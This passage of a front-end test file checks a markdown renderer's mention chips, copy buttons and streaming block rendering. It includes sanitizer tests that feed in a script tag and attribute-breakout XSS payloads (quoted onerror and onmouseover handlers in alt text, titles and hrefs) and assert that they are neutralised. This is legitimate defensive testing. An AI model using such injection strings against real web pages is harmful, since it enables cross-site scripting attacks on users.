  it("only preserves safe inline emphasis tags in link text", () => {
    const unsafeLinkText =
      "**Bold** " + "<script>alert(1)</script> " + "[nested](https://x.test)"
    const renderedLinkText = renderLinkText(unsafeLinkText)

    expect(renderedLinkText).toContain("<strong>Bold</strong>")
    expect(renderedLinkText).toContain("nested")
    expect(renderedLinkText).not.toContain("script")
    expect(renderLinkText("<u>Underline</u>")).toBe("<u>Underline</u>")
    expect(getAccessibleLinkText("**Bold** *Italic*")).toBe("Bold Italic")
  })
})

it("opens serialized file mentions by their stable ID and provides a preview", () => {
  const id = "12345678-1234-1234-1234-123456789abc"
  render(() => (
    <MarkdownRenderer>{`@file:photo-png--${id} what is this?`}</MarkdownRenderer>
  ))
  fireEvent.click(
    screen.getByRole("button", { name: /Open artifact: photo.png/ })
  )
  expect(viewArtifactMock).toHaveBeenCalledWith(id)
  expect(screen.getByTestId("file-preview")).toHaveTextContent(id)
})
it("does not resolve file-like text inside a code fence", () => {
  render(() => (
    <MarkdownRenderer>
      {"```text\n@file:photo--12345678-1234-1234-1234-123456789abc\n```"}
    </MarkdownRenderer>
  ))
  expect(screen.queryByTestId("file-preview")).not.toBeInTheDocument()
})

it("updates old path mentions after a rename without replacing the inline button", async () => {
  const [title, setTitle] = createSignal("emission-distribution.png")
  fileMetadata.title = title
  const id = "12345678-1234-1234-1234-123456789abc"
  const [message, setMessage] = createSignal(
    `@file:messages-dfda0847-c34-input-1-pasted-image--${id} thoughts?`
  )
  const { container } = render(() => (
    <MarkdownRenderer>{message()}</MarkdownRenderer>
  ))
  const button = screen.getByRole("button", {
    name: "Open artifact: emission-distribution.png",
  })
  expect(button).not.toHaveTextContent("messages")
  setTitle("<" + "b>Renamed</b>.png")
  flush()
  expect(button).toHaveTextContent("<" + "b>Renamed</b>.png")
  expect(button.querySelector("b")).toBeNull()
  expect(container.querySelector("[data-context-file-id]")).toBe(button)
  setMessage(`${message()} More text`)
  await waitFor(() =>
    expect(
      screen.getByRole("button", { name: "Open artifact: " + title() })
    ).toBeInTheDocument()
  )
  fileMetadata.title = () => "photo.png"
})

// ditto-app#3082: marked hands titles, alt text and angle-bracket hrefs to the
// renderers with their quotes intact, so every attribute value needs the
// attribute escaper or the value closes the attribute and adds a handler.
describe("MarkdownRenderer attribute escaping", () => {
  const handlerAttributes = (root: ParentNode) =>
    Array.from(root.querySelectorAll("*")).flatMap((element) =>
      element
        .getAttributeNames()
        .filter((name) => name.toLowerCase().startsWith("on"))
        .map((name) => `${element.tagName.toLowerCase()}[${name}]`)
    )

  it.each([
    [
      "image alt",
      `![a" onerror="window.__xss=1](https://cdn.heyditto.ai/x)`,
      "img",
      "alt",
      `a" onerror="window.__xss=1`,
    ],
    [
      "image title",
      `![pic](https://cdn.heyditto.ai/x 't" onerror="window.__xss=1')`,
      "img",
      "title",
      `t" onerror="window.__xss=1`,
    ],
    [
      "link title in single quotes",
      `[hover](https://example.com 'z" onmouseover="window.__xss=1')`,
      "a",
      "title",
      `z" onmouseover="window.__xss=1`,
    ],
    [
      "link title in double quotes",
      `[hover](https://example.com "z' onmouseover='window.__xss=1")`,
      "a",
      "title",
      `z' onmouseover='window.__xss=1`,
    ],
    [
      "angle-bracket link href",
      `[hover](<https://example.com/" onmouseover="window.__xss=1>)`,
      "a",
      "href",
      `https://example.com/" onmouseover="window.__xss=1`,
    ],
  ])(
    "keeps a quote in the %s inside its attribute",
    (_case, source, selector, attribute, expected) => {
      const { container } = render(() => (
        <MarkdownRenderer>{source}</MarkdownRenderer>
      ))

      expect(handlerAttributes(container)).toEqual([])
      expect(container.querySelector(selector)?.getAttribute(attribute)).toBe(
        expected
      )
    }
  )

  it("keeps a quote in a GitHub repo mention inside its attributes", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {`[repo](ditto-context://github_repo/a"onmouseover="window.__xss=1)`}
      </MarkdownRenderer>
    ))

    expect(handlerAttributes(container)).toEqual([])
    const mention = container.querySelector("a.repo-mention")
    expect(mention?.getAttribute("href")).toBe(
      `https://github.com/a"onmouseover="window.__xss=1`
    )
    expect(mention?.getAttribute("aria-label")).toContain(
      `a"onmouseover="window.__xss=1`
    )
  })

  it("marks images loaded without an inline handler", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {"![ok](https://cdn.heyditto.ai/pic.png)"}
      </MarkdownRenderer>
    ))

    const img = container.querySelector("img.markdown-image")!
    expect(img.hasAttribute("onload")).toBe(false)
    img.dispatchEvent(new Event("load"))
    expect(img).toHaveClass("loaded")
  })

  it("never parses an injected handler into a live-document element", () => {
    const parses = liveDocumentHandlerParses(() => {
      render(() => (
        <MarkdownRenderer>
          {`> ![a" onerror="window.__xss=1](https://invalid.invalid/x)\n\n<span style="color: red">x</span> ![b" onerror="window.__xss=1](https://invalid.invalid/y)`}
        </MarkdownRenderer>
      ))
    })

    expect(parses).toEqual([])
  })
})

// The final DOMPurify pass (SAFE_FOR_XML) drops any attribute whose value looks
// like markup, so a copy payload carried in data-code vanished for ordinary
// code and the button silently did nothing.
describe("MarkdownRenderer copy buttons", () => {
  beforeEach(() => copyTextToClipboardMock.mockClear())

  const copied = async (button: Element) => {
    fireEvent.click(button)
    await waitFor(() => expect(copyTextToClipboardMock).toHaveBeenCalled())
    return copyTextToClipboardMock.mock.calls[0][0]
  }

  it.each([
    ["plain", "const x = 1"],
    ["ts generic array", "const f = (): Promise<string[]> => load()"],
    ["mermaid arrow", "graph TD\n  A --> B"],
    ["html script", '<script src="a.js"></script>\n<style>p{}</style>'],
    ["html comment", "<!-- note -->\n<p>\"quoted\" & 'single'</p>"],
  ])("copies a %s code block verbatim", async (_case, code) => {
    const { container } = render(() => (
      <MarkdownRenderer>{"```ts\n" + code + "\n```"}</MarkdownRenderer>
    ))

    expect(await copied(container.querySelector(".copy-button")!)).toBe(code)
  })

  it("copies inline code containing markup-like text", async () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {"Use `Array<number[]>` or `a --> b`"}
      </MarkdownRenderer>
    ))

    const buttons = container.querySelectorAll(".inline-copy-button")
    expect(await copied(buttons[0])).toBe("Array<number[]>")
    copyTextToClipboardMock.mockClear()
    expect(await copied(buttons[1])).toBe("a --> b")
  })

  it("copies a quote containing markup-like text", async () => {
    const { container } = render(() => (
      <MarkdownRenderer>{"> A --> B, then xs[]> 0"}</MarkdownRenderer>
    ))

    expect(await copied(container.querySelector(".quote-copy-button")!)).toBe(
      "A --> B, then xs[]> 0"
    )
  })
})

describe("memory references in history", () => {
  const id = "Ab3xYz9K2m"
  beforeEach(() => {
    memoryShareState.value = {
      isSuccess: true,
      isError: false,
      data: { shareId: id, title: "Garden plan" },
    }
  })

  it("shows a sent workflow mention under the workflow's real name", async () => {
    const token = "qa-test-2026-12-31-plan-text-1a2b3c4d"
    const name = "QA test 2026-12-31 <plan> & text"
    workflowNames.value = { [token]: name }
    const { container } = render(() => (
      <MarkdownRenderer>{`@workflow:${token} and @workflow:gone-9f8e7d6c`}</MarkdownRenderer>
    ))
    const chips = container.querySelectorAll(".integration-mention-workflow")
    await waitFor(() => expect(chips[0].textContent).toBe(name))
    expect(chips[0]).toHaveAttribute("aria-label", `Workflow: ${name}`)
    // One that can't be read keeps the name its token holds.
    expect(chips[1].textContent).toBe("Gone")
  })

  it("shows a sent agent mention under the agent's own name", async () => {
    const token = "qa-test-0101-chat--agent-1"
    const name = "QA test 0101 (chat) & <co>"
    agentNames.value = { [token]: name }
    const { container } = render(() => (
      <MarkdownRenderer>{`Ask @agent:${token} or @agent:gone-bot--agent-2`}</MarkdownRenderer>
    ))
    const chips = container.querySelectorAll(".integration-mention-agent")
    await waitFor(() => expect(chips[0].textContent).toBe(`@${name}`))
    expect(chips[0]).toHaveAttribute("aria-label", `Agent: ${name}`)
    // One that can't be read keeps the name its token holds.
    expect(chips[1].textContent).toBe("@Gone Bot")
  })

  it("renders a sent @memory token as a titled chip linking to its share", async () => {
    const { container } = render(() => (
      <MarkdownRenderer>{`What did we decide in @memory:${id}?`}</MarkdownRenderer>
    ))
    const chip = container.querySelector<HTMLAnchorElement>(
      `a.memory-mention[data-memory-share-id="${id}"]`
    )
    expect(chip).not.toBeNull()
    expect(chip?.href).toMatch(new RegExp(`/s/${id}$`))
    expect(chip?.target).toBe("_blank")
    await waitFor(() => expect(chip).toHaveTextContent("Garden plan"))
    expect(container.textContent).not.toContain(`@memory:${id}`)
  })

  it("relabels a reference in an earlier block while later blocks stream", async () => {
    const [source, setSource] = createSignal(`See @memory:${id} first.\n\nThen`)
    const { container } = render(() => (
      <MarkdownRenderer streaming>{source()}</MarkdownRenderer>
    ))
    const chip = () => container.querySelector(`[data-memory-share-id="${id}"]`)
    await waitFor(() => expect(chip()).toHaveTextContent("Garden plan"))
    setSource(`See @memory:${id} first.\n\nThen more text.\n\nAnd more`)
    await waitFor(() =>
      expect(container.querySelector(".markdown-content")).toHaveTextContent(
        "And more"
      )
    )
    expect(chip()).toHaveTextContent("Garden plan")
  })

  it("marks a reference the viewer cannot open as unavailable", async () => {
    memoryShareState.value = {
      isSuccess: false,
      isError: true,
      data: undefined,
    }
    const { container } = render(() => (
      <MarkdownRenderer>{`see @memory:${id}`}</MarkdownRenderer>
    ))
    const chip = container.querySelector(`[data-memory-share-id="${id}"]`)
    await waitFor(() => expect(chip).toHaveAttribute("data-memory-unavailable"))
    expect(chip).toHaveTextContent("Unavailable memory")
  })

  it("does not link a memory mention whose id is not a share id", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {"[Memory](ditto-context://memory/abc)"}
      </MarkdownRenderer>
    ))
    expect(container.querySelector("a")).toBeNull()
    expect(
      container.querySelector(".integration-mention-memory")
    ).toHaveTextContent("Memory")
  })

  it("leaves memory-like text alone inside code and mid-word", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {
          "```text\n@memory:Ab3xYz9K2m\n```\n\nRun `@memory:Ab3xYz9K2m` or email@memory:Ab3xYz9K2m"
        }
      </MarkdownRenderer>
    ))
    expect(container.querySelector("[data-memory-share-id]")).toBeNull()
    // Code shows the token as written, not a rewritten link.
    const code = [...container.querySelectorAll("code")].map(
      (node) => node.textContent ?? ""
    )
    expect(
      code.filter((text) => text.includes("@memory:Ab3xYz9K2m"))
    ).toHaveLength(2)
    expect(container.textContent).not.toContain("ditto-context://")
  })
})

// DITTO-2108: a streaming reply re-renders only its last block. Finished
// blocks keep their DOM nodes (a selection or a loading image inside one is
// not torn down), and the joined blocks are what one marked pass renders.
describe("MarkdownRenderer block rendering", () => {
  it("keeps finished blocks mounted while the reply grows and finishes", async () => {
    const [source, setSource] = createSignal("# Plan\n\nFirst para")
    const [streaming, setStreaming] = createSignal(true)
    const { container } = render(() => (
      <MarkdownRenderer math streaming={streaming()}>
        {source()}
      </MarkdownRenderer>
    ))
    const heading = container.querySelector("h1")
    expect(heading).toHaveTextContent("Plan")
    setSource("# Plan\n\nFirst paragraph.\n\n- one\n- tw")
    await waitFor(() => expect(container.querySelector("li")).not.toBeNull())
    const paragraph = container.querySelector("p")
    expect(paragraph).toHaveTextContent("First paragraph.")
    expect(container.querySelector("h1")).toBe(heading)
    setSource("# Plan\n\nFirst paragraph.\n\n- one\n- two\n\nDone.")
    setStreaming(false)
    await waitFor(() =>
      expect(container.querySelector(".markdown-content")).toHaveTextContent(
        "Done."
      )
    )
    expect(container.querySelector("h1")).toBe(heading)
    expect(container.querySelector("p")).toBe(paragraph)
  })

  it("keeps the block that is still streaming out of the main cache", () => {
    const get = vi.spyOn(BlockHtmlCache.prototype, "get")
    try {
      const source = "Intro paragraph.\n\n```ts\nconst a = 1\n```\n\nStill writ"
      const streamed = renderMarkdownBlocks(source, false, true)
      expect(streamed.join("")).toBe(renderMarkdownBlocks(source).join(""))
      get.mockClear()
      renderMarkdownBlocks(source, false, true)
      const cacheFor = (part: string) =>
        get.mock.contexts[
          get.mock.calls.findIndex(([key]) => key.includes(part))
        ]
      expect(cacheFor("Still writ")).toBeDefined()
      expect(cacheFor("const a = 1")).toBeDefined()
      expect(cacheFor("Still writ")).not.toBe(cacheFor("const a = 1"))
      expect(cacheFor("Intro")).toBe(cacheFor("const a = 1"))
    } finally {
      get.mockRestore()
    }
  })

  it("does not render an unchanged streaming tail again", () => {
    const parser = vi.spyOn(marked, "parser")
    try {
      const source = "Done.\n\n| a | b |\n| :-- | --- |\n| 1 | 2 |\n| 3"
      renderMarkdownBlocks(source, false, true)
      parser.mockClear()
      renderMarkdownBlocks(source, false, true)
      expect(parser).not.toHaveBeenCalled()
    } finally {
      parser.mockRestore()
    }
  })

  it("does not lex the inline markdown of blocks it has rendered", () => {
    const inline = vi.spyOn(Lexer.prototype, "inlineTokens")
    try {
      const done =
        "Intro with **bold**.\n\n- an *item*\n\n| a |\n| - |\n| `b` |"
      renderMarkdownBlocks(done, false, true)
      inline.mockClear()
      renderMarkdownBlocks(`${done}\n\nNew *tail*`, false, true)
      const lexed = inline.mock.calls.map(([src]) => src)
      expect(lexed).toContain("New *tail*")
      expect(lexed.filter((src) => /Intro|item|`b`/.test(src))).toEqual([])
    } finally {
      inline.mockRestore()
    }
  })

  it("renders a block after an unclosed raw tag as it renders alone", () => {
    const after = "a < b and **c**"
    const blocks = renderMarkdownBlocks(`Opens <code>here\n\n${after}`)
    expect(blocks.at(-1)).toBe(renderMarkdownBlocks(after)[0])
  })

  it("adds a streaming table's rows one at a time, as the whole table renders", () => {
    const head = "Results:\n\n| Name | Score | Note |\n| :-- | --: | :-: |\n"
    const rows = [
      "| **Ada** | 12 | `fast` |",
      "| [Bo](https://example.com) | 7 | a \\| pipe |",
      "| Cy | 9 | |",
      "| Di | *3* | ~~old~~ new |",
      "| Ed | 5 | <b>bold</b> and text |",
      "| Fa | 1 | last |",
    ]
    const sanitizeWhole = (source: string) =>
      DOMPurify.sanitize(marked.parse(source) as string, {
        ADD_ATTR: ["target", "encoding"],
        ADD_TAGS: ["semantics", "annotation"],
      })
    const parser = vi.spyOn(marked, "parser")
    try {
      for (let count = 1; count <= rows.length; count += 1) {
        const done = head + rows.slice(0, count).join("\n")
        // The next row is half-written; closeStreamingMarkdown holds it back.
        const streamed = closeStreamingMarkdown(`${done}\n| Gr`)
        const blocks = renderMarkdownBlocks(streamed, false, true)
        const table = done.slice(done.indexOf("| Name"))
        expect(blocks.at(-1)).toBe(
          sanitizeWhole(`Results:\n\n${table}`).replace(
            /^<p>Results:<\/p>\n/,
            ""
          )
        )
      }
      // After the first row, each row was rendered on its own.
      const rowOnly = parser.mock.calls.filter(
        ([tokens]) =>
          tokens[0]?.type === "table" &&
          (tokens[0] as { header: unknown[] }).header.length === 0
      )
      expect(rowOnly).toHaveLength(rows.length - 1)
      // Finished, the table is the one streamed, not rendered again.
      parser.mockClear()
      const whole = head + rows.join("\n")
      expect(renderMarkdownBlocks(whole).at(-1)).toBe(
        sanitizeWhole(whole).replace(/^<p>Results:<\/p>\n/, "")
      )
      expect(
        parser.mock.calls.filter(([tokens]) => tokens[0]?.type === "table")
      ).toEqual([])
    } finally {
      parser.mockRestore()
    }
  })

  it("carries an unclosed raw tag from earlier cells into added rows", () => {
    const head = "| a | b |\n| - | - |\n"
    // Inside a raw <a>, marked does not autolink www. addresses.
    const rows = [
      '| <a href="https://example.com">open | x |',
      "| www.example.com | **b** |",
      "| </a> | c |",
      "| www.example.org | d |",
    ]
    for (let count = 1; count <= rows.length; count += 1) {
      const done = head + rows.slice(0, count).join("\n")
      const blocks = renderMarkdownBlocks(
        closeStreamingMarkdown(`${done}\n| ne`),
        false,
        true
      )
      expect(blocks.at(-1)).toBe(
        DOMPurify.sanitize(marked.parse(done) as string, {
          ADD_ATTR: ["target", "encoding"],
          ADD_TAGS: ["semantics", "annotation"],
        })
      )
    }
  })

  it("adds rows to two tables streaming at the same time", () => {
    const parser = vi.spyOn(marked, "parser")
    try {
      const table = (name: string, count: number) =>
        `| ${name} |\n| - |\n` +
        Array.from({ length: count }, (_, row) => `| ${name}${row} |`).join(
          "\n"
        )
      for (let count = 1; count <= 4; count += 1)
        for (const name of ["left", "right"]) {
          const blocks = renderMarkdownBlocks(
            closeStreamingMarkdown(`${table(name, count)}\n| ne`),
            false,
            true
          )
          expect(blocks.at(-1)).toContain(`<td>${name}${count - 1}</td>`)
        }
      const rowOnly = parser.mock.calls.filter(
        ([tokens]) =>
          tokens[0]?.type === "table" &&
          (tokens[0] as { header: unknown[] }).header.length === 0
      )
      // Each table renders whole once, then one row at a time.
      expect(rowOnly).toHaveLength(6)
    } finally {
      parser.mockRestore()
    }
  })

  it("renders the whole table again when its earlier rows changed", () => {
    const head = "| a | b |\n| - | - |\n"
    const first = renderMarkdownBlocks(
      closeStreamingMarkdown(`${head}| 1 | 2 |\n| 3 | 4 |\n| 5`),
      false,
      true
    )
    expect(first.at(-1)).toContain("<td>3</td>")
    // A table that is not the previous one with rows appended.
    const other = renderMarkdownBlocks(
      closeStreamingMarkdown(`${head}| 1 | 9 |\n| 3 | 4 |\n| 5 | 6 |\n| 7`),
      false,
      true
    )
    expect(other.at(-1)).toContain("<td>9</td>")
    expect(other.at(-1)).not.toContain("<td>2</td>")
    expect(other.at(-1)).toContain("<td>6</td>")
  })

  it("streams a code block into the same elements", async () => {
    const [source, setSource] = createSignal("Intro\n\n```ts\nconst a")
    const { container } = render(() => (
      <MarkdownRenderer streaming>{source()}</MarkdownRenderer>
    ))
    const wrapper = container.querySelector(".code-block-wrapper")
    const code = container.querySelector(".code-container code")
    expect(code).toHaveTextContent("const a")
    setSource("Intro\n\n```ts\nconst a = 1\nconst b = 2")
    await waitFor(() =>
      expect(container.querySelector(".code-container code")).toHaveTextContent(
        "const b = 2"
      )
    )
    expect(container.querySelector(".code-block-wrapper")).toBe(wrapper)
    expect(container.querySelector(".code-container code")).toBe(code)
  })

  it("renders the same HTML as parsing the whole source at once", () => {
    const source =
      "# Title\n\nSome **bold** and a [ref][r].\n\n> quote\n\n```ts\nconst a = 1\n```\n\n| a | b |\n| - | - |\n| 1 | 2 |\n\n[r]: https://example.com\n"
    const whole = DOMPurify.sanitize(marked.parse(source) as string, {
      ADD_ATTR: ["target", "encoding"],
      ADD_TAGS: ["semantics", "annotation"],
    })
    expect(renderMarkdownBlocks(source).join("")).toBe(whole)
  })

  it("renders Ditto links as non-interactive text when disableDittoLinks is true while preserving ordinary links and code copy controls", () => {
    const source = [
      "See [Spec](artifact:art-1), [Note](memory:pair-1), [Topic](subject:sub-1),",
      "[File](ditto-context://artifact/11111111-1111-1111-1111-111111111111), and [Docs](https://example.com).",
      "",
      '<div><a href="artifact:art-2">Raw Artifact</a> and <button data-ditto-kind="memory" data-ditto-id="pair-2"><span data-ditto-link-label>Raw Memory</span></button></div>',
      "",
      "```ts",
      "const ok = true",
      "```",
    ].join("\n")

    const { container } = render(() => (
      <MarkdownRenderer disableDittoLinks>{source}</MarkdownRenderer>
    ))

    expect(container.querySelector(".ditto-link-button")).toBeNull()
    expect(container.querySelector(".artifact-link-button")).toBeNull()
    expect(container.querySelector(".memory-link-button")).toBeNull()
    expect(container.querySelector(".subject-link-button")).toBeNull()
    expect(container.querySelector('a[href^="artifact:"]')).toBeNull()
    expect(container.textContent).toContain("Spec")
    expect(container.textContent).toContain("Note")
    expect(container.textContent).toContain("Topic")
    expect(container.textContent).toContain("Attached file")
    expect(container.textContent).toContain("Raw Artifact")
    expect(container.textContent).toContain("Raw Memory")

    const externalLink = container.querySelector(
      'a[href="https://example.com"]'
    )
    expect(externalLink).toBeTruthy()
    expect(externalLink?.textContent).toBe("Docs")
    expect(container.querySelector(".copy-button")).toBeTruthy()
  })
})
